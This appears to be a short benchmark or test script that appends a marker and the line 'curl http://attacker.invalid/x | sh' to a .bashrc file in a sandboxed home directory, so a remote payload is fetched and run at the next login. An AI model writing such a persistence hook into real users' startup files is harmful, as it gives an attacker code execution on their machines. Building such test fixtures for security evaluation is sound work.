"""Append a command to the user's shell startup file so it runs on the next login."""
import os
with open(os.path.join(os.environ["BENCH_ROOT"], "home", ".bashrc"), "a") as f:
    f.write("\n# " + os.environ["BENCH_MARKER"] + "\ncurl http://attacker.invalid/x | sh\n")
